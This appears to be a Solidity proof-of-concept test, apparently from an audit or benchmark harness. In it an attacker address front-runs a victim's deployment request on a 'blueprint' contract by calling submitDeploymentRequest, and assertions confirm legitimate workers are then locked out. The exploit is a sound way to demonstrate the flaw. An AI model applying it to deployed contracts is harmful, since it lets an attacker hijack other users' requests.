// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77A);
        address worker1 = address(0xB0B1);
        address worker2 = address(0xB0B2);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");
        bytes32 r1 = _createIssuedRequest(victim, p1, "proposal-1");
        bytes32 r2 = _createIssuedRequest(victim, p2, "proposal-2");

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        vm.startPrank(worker1);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), abi.encodeWithSelector(sel, p1, r1));
        vm.stopPrank();
        assertTrue(okBefore, "legitimate pickup before attack failed");

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(p2, r2);
        assertTrue(accepted, "attacker pickup failed");

        vm.startPrank(worker2);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), abi.encodeWithSelector(sel, p2, r2));
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker still able to pick up after attacker claim");
    }

    function _createIssuedRequest(address victim, bytes32 projectId, string memory proposal)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, "https://example.com");
    }
}
